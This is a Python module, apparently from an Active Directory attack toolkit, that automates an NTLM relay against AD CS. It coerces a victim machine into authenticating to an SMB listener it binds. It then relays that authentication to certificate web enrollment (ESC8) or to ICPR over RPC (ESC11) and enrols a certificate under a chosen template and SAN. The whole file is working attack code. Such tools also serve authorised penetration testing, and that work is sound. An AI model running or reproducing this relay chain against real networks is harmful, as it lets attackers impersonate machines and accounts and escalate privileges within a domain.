from __future__ import annotations

import json
import logging
import socket
import subprocess
import sys
import threading
from collections.abc import Callable
from dataclasses import dataclass
from typing import Any

from ce2t.exceptions import CE2TError
from ce2t.models.certificate import Disposition, EnrollmentOutcome
from ce2t.transport.auth import CredentialMaterial
from ce2t.transport.relay.coerce import METHODS, coerce
from ce2t.transport.relay.icpr_enrollment import IcprEnrollment
from ce2t.transport.relay.smb_listener import SMB_PORT, SmbRelayListener
from ce2t.transport.relay.web_enrollment import WebEnrollment

# How long the worker may outlive the relay deadline while it finishes enrolling.
WORKER_MARGIN = 45
COERCE_MODES = ("auto", "listen")
# What the authentication is relayed to: /certsrv over HTTP (ESC8) or ICPR over RPC (ESC11).
HTTP, RPC = "http", "rpc"
# Long enough for a full coercion sweep to finish: every method, every pipe, and a
# connect timeout on each pipe a silent victim never answers.
DEFAULT_TIMEOUT = 300
_EMIT_LOCK = threading.Lock()


@dataclass(frozen=True, slots=True)
class CoercionRecord:
    method: str
    coerced: bool
    detail: str


@dataclass(frozen=True, slots=True)
class RelayOutcome:
    """What one relay run established; `enrollment` is absent unless a victim arrived."""

    listener: str = ""
    identity: str = ""
    enrollment: EnrollmentOutcome | None = None
    coercion: tuple[CoercionRecord, ...] = ()
    errors: tuple[str, ...] = ()


class NtlmRelay:
    """Runs one relay in a separate process, as the other impacket paths do."""

    def run(
        self,
        *,
        url: str = "",
        protocol: str = HTTP,
        ca_host: str = "",
        ca_name: str = "",
        template: str,
        csr: bytes,
        victim: str,
        listener: str = "",
        bind_address: str = "0.0.0.0",  # noqa: S104 - a victim connects from outside
        port: int = SMB_PORT,
        endpoint_address: str = "",
        san: str = "",
        mode: str = "auto",
        methods: tuple[str, ...] = METHODS,
        smb2: bool = True,
        domain: str = "",
        credentials: CredentialMaterial | None = None,
        timeout: float = DEFAULT_TIMEOUT,
        progress: Callable[[str], None] = lambda _: None,
    ) -> RelayOutcome:
        payload = json.dumps(
            {
                "url": url,
                "protocol": protocol,
                "ca_host": ca_host,
                "ca_name": ca_name,
                "endpoint_address": endpoint_address,
                "template": template,
                "csr": csr.hex(),
                "san": san,
                "victim": victim,
                "listener": listener,
                "bind_address": bind_address,
                "port": port,
                "mode": mode,
                "methods": list(methods),
                "smb2": smb2,
                "timeout": timeout,
                "domain": domain,
                "username": credentials.username if credentials else "",
                "secret": credentials.secret if credentials else "",
                "method": credentials.method.value if credentials else "",
                "kdc_host": credentials.kdc_host if credentials else "",
            }
        )
        try:
            # Fixed interpreter and module; the secret travels on stdin only.
            process = subprocess.Popen(  # noqa: S603
                [sys.executable, "-m", "ce2t.transport.relay.ntlm_relay"],
                stdin=subprocess.PIPE,
                stdout=subprocess.PIPE,
                stderr=subprocess.DEVNULL,
                text=True,
            )
        except OSError:
            return RelayOutcome(errors=("The relay worker could not be started",))
        # The worker bounds its own waits; this only stops one that stopped reporting.
        expired = threading.Event()

        def expire() -> None:
            expired.set()
            process.kill()

        guard = threading.Timer(timeout + WORKER_MARGIN, expire)
        guard.start()
        outcome: RelayOutcome | None = None
        try:
            if process.stdin is not None:
                process.stdin.write(payload)
                process.stdin.close()
            # Each line is one event, so a long wait reports itself as it happens.
            for line in process.stdout or ():
                event = _event(line)
                if event is None:
                    continue
                if "progress" in event:
                    progress(str(event["progress"]))
                elif "outcome" in event:
                    outcome = _outcome(event["outcome"])
            process.wait()
        except (OSError, ValueError, TypeError, KeyError):
            return RelayOutcome(errors=("The relay response was unavailable or malformed",))
        finally:
            guard.cancel()
            if process.poll() is None:
                process.kill()
        if outcome is None:
            if expired.is_set():
                return RelayOutcome(errors=("The relay worker exceeded its deadline",))
            return RelayOutcome(errors=("The relay worker reported no outcome",))
        return outcome


def relay(
    payload: dict[str, Any], report: Callable[[str], None] = lambda _: None
) -> RelayOutcome:
    """Bind, coerce, relay one authentication and enrol with it.

    report is called as each stage completes, so the operator is not left watching a
    silent wait that can last as long as TIMEOUT.
    """
    victim = str(payload["victim"])
    address = str(payload.get("listener") or "") or local_address(victim)
    listener = SmbRelayListener(
        port=int(payload.get("port", SMB_PORT)),
        address=str(payload.get("bind_address") or "0.0.0.0"),  # noqa: S104
        smb2=bool(payload.get("smb2", True)),
    )
    relayed = threading.Event()
    records: list[CoercionRecord] = []
    errors: list[str] = []
    target: WebEnrollment | IcprEnrollment | None = None
    worker: threading.Thread | None = None
    bound = int(payload.get("port", SMB_PORT))
    identity = ""
    enrollment: EnrollmentOutcome | None = None
    failure: str | None = None
    quiet = threading.Lock()

    def announce(text: str) -> None:
        # A victim answers before its coercion call returns, so that call's reply would
        # land among the enrollment stages. The outcome carries every attempt anyway.
        with quiet:
            if not relayed.is_set():
                report(text)

    try:
        endpoint_address = str(payload.get("endpoint_address", ""))
        if str(payload.get("protocol", HTTP)) == RPC:
            host = str(payload["ca_host"])
            report(f"Resolving the ICPR endpoint of {host}")
            target = IcprEnrollment(host, str(payload["ca_name"]), address=endpoint_address)
            # Established before a victim is spent: an unreachable endpoint cannot be relayed to.
            report(f"ICPR answers on {target.negotiate()}")
        else:
            url = str(payload["url"])
            report(f"Checking {url} for NTLM")
            target = WebEnrollment(url, address=endpoint_address)
            # Established before a victim is spent: an endpoint without NTLM cannot be relayed.
            scheme = target.negotiate()
            report(f"{url} offers {scheme}")
        _, bound = listener.bind()
        report(f"Listening on {address}:{bound}")
        timeout = float(payload.get("timeout", DEFAULT_TIMEOUT))
        if str(payload.get("mode", "auto")) == "auto":
            worker = threading.Thread(
                target=_trigger,
                args=(payload, victim, address, relayed, records, errors, announce),
                daemon=True,
            )
            worker.start()
        else:
            report(f"Waiting up to {timeout:.0f}s for an authentication; trigger it now")
        identity = str(listener.serve_once(target, timeout=timeout))
        with quiet:
            relayed.set()
        report(f"Relayed the authentication of {identity}")
        template = str(payload["template"])
        report(f"Requesting {template}")
        enrollment = target.enroll(
            bytes.fromhex(str(payload["csr"])),
            template,
            str(payload.get("san", "")),
        )
        report(f"The CA answered {enrollment.disposition.value}")
    except CE2TError as exc:
        failure = str(exc)
    finally:
        # Let a coercion thread stop at its next method rather than contacting the victim again.
        with quiet:
            relayed.set()
        if worker is not None:
            worker.join(timeout=10)
        listener.close()
        if target is not None:
            target.close()
    # Built after the coercion thread was joined, so its attempts are reported even when
    # the relay failed before it finished: "nothing arrived" and "nothing was triggered"
    # are different diagnoses.
    return RelayOutcome(
        listener=f"{address}:{bound}",
        identity=identity,
        enrollment=enrollment,
        coercion=tuple(records),
        errors=(*errors, *((failure,) if failure is not None else ())),
    )


def local_address(victim: str) -> str:
    """The address this host routes to the victim from; a UDP connect sends nothing."""
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as probe:
            probe.connect((victim, SMB_PORT))
            return str(probe.getsockname()[0])
    except OSError:
        return ""


def _trigger(
    payload: dict[str, Any],
    victim: str,
    address: str,
    relayed: threading.Event,
    records: list[CoercionRecord],
    errors: list[str],
    report: Callable[[str], None] = lambda _: None,
) -> None:
    """Coerce the victim toward the bound listener, stopping once one answered."""
    victim_payload = {
        "address": victim,
        "remote_name": str(payload.get("victim_name") or victim),
        "domain": str(payload.get("domain", "")),
        "username": str(payload.get("username", "")),
        "secret": str(payload.get("secret", "")),
        "method": str(payload.get("method", "")),
        "kdc_host": str(payload.get("kdc_host", "")),
    }
    methods = tuple(str(name) for name in payload.get("methods", METHODS))
    try:
        attempts = coerce(
            victim_payload,
            address,
            methods=methods,
            stop=relayed.is_set,
            announce=report,
        )
    except CE2TError as exc:
        errors.append(str(exc))
        return
    records.extend(
        CoercionRecord(attempt.method, attempt.coerced, attempt.detail)
        for attempt in attempts
    )


def to_dict(outcome: RelayOutcome) -> dict[str, Any]:
    """Serialize for the worker boundary; the certificate travels as hex."""
    enrollment = outcome.enrollment
    return {
        "listener": outcome.listener,
        "identity": outcome.identity,
        "enrollment": None
        if enrollment is None
        else {
            "disposition": enrollment.disposition.value,
            "request_id": enrollment.request_id,
            "message": enrollment.message,
            "certificate": (
                enrollment.certificate.hex() if enrollment.certificate is not None else None
            ),
            "errors": list(enrollment.errors),
        },
        "coercion": [
            {"method": item.method, "coerced": item.coerced, "detail": item.detail}
            for item in outcome.coercion
        ],
        "errors": list(outcome.errors),
    }


def _outcome(value: Any) -> RelayOutcome:
    if not isinstance(value, dict):
        raise ValueError("Expected a relay outcome object")
    enrollment = value.get("enrollment")
    return RelayOutcome(
        listener=str(value.get("listener", "")),
        identity=str(value.get("identity", "")),
        enrollment=None if enrollment is None else _enrollment(enrollment),
        coercion=tuple(
            CoercionRecord(
                method=str(item["method"]),
                coerced=bool(item["coerced"]),
                detail=str(item["detail"]),
            )
            for item in value.get("coercion", ())
        ),
        errors=tuple(str(item) for item in value.get("errors", ())),
    )


def _enrollment(value: Any) -> EnrollmentOutcome:
    if not isinstance(value, dict):
        raise ValueError("Expected an enrollment object")
    certificate = value.get("certificate")
    return EnrollmentOutcome(
        disposition=Disposition(str(value["disposition"])),
        request_id=int(value.get("request_id", 0)),
        message=str(value.get("message", "")),
        errors=tuple(str(item) for item in value.get("errors", ())),
        certificate=bytes.fromhex(certificate) if certificate else None,
    )


def _event(line: str) -> dict[str, Any] | None:
    """One line of the worker's output, or None when it is not an event."""
    text = line.strip()
    if not text:
        return None
    try:
        event = json.loads(text)
    except ValueError:
        return None
    return event if isinstance(event, dict) else None


def emit(text: str) -> None:
    """Report one stage to the parent, flushed so it arrives while the relay waits.

    The coercion thread reports too, so the lock keeps two events from interleaving.
    """
    with _EMIT_LOCK:
        print(json.dumps({"progress": text}), flush=True)


def main() -> None:
    """Worker entry point: JSON payload on stdin, progress then outcome events on stdout."""
    logging.disable(logging.CRITICAL)
    try:
        outcome = relay(json.load(sys.stdin), report=emit)
    except Exception:
        outcome = RelayOutcome(errors=("The relay worker failed; details redacted",))
    print(json.dumps({"outcome": to_dict(outcome)}), flush=True)


if __name__ == "__main__":
    main()
